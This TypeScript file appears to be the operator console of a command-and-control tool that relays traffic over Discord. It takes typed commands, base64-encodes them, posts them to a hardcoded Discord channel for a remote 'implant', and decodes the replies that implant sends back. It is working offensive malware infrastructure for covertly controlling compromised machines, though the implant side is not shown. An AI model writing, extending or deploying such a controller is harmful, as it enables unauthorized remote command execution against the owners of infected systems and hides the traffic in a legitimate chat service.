import startGateway from "./discord/handlers/gateway/index.ts";
import conf from "./config.ts"
import { trimPrefix, trimSuffix } from "./utils/strings.ts";
import readline from "readline";
import sendMessage from "./discord/handlers/message_send/index.ts";
import { sleep } from "./utils/sleep.ts";

startGateway({
  token: conf.token,
  intents: (1 << 0) | (1 << 9) | (1 << 12) | (1 << 15),
  onOp2: () => {
    console.log("[?] Connected to Discord");
    console.log("[?] Authenticating");
    
  },
  onMessageCreate: async (msg) => {
    if (!(msg.author.id == conf.implantId)) return;
    if (!msg.content) return;
    
    const payloadRaw = Buffer.from(msg.content, 'base64').toString('utf8');
    const payload = trimSuffix(trimPrefix(payloadRaw.trim(), "c2-over-discord:client:\n```\n"), "\n```").trim();
    
    console.log(`[?] Recv data from ${msg.author.id}: ${payload}`);
    
  }
  
})

const rl = readline.createInterface({
  input: process.stdin,
  output: process.stdout,
  
})

rl.setPrompt("-> ");
rl.on("line", async (cmd) => {
  if (!(cmd.trim())) return;
  const raw = `c2-over-discord:server:\n\`\`\`\n${cmd}\n\`\`\``
  sendMessage({
    token: conf.token,
    channelId: "1466109776847962205",
    content: Buffer.from(raw).toString('base64')
  })
  rl.setPrompt("-> ");
  rl.prompt();
})

rl.on("close", () => {
  console.log("\n[?] Exiting");
  process.exit(0);
})

await sleep(2000)
rl.prompt();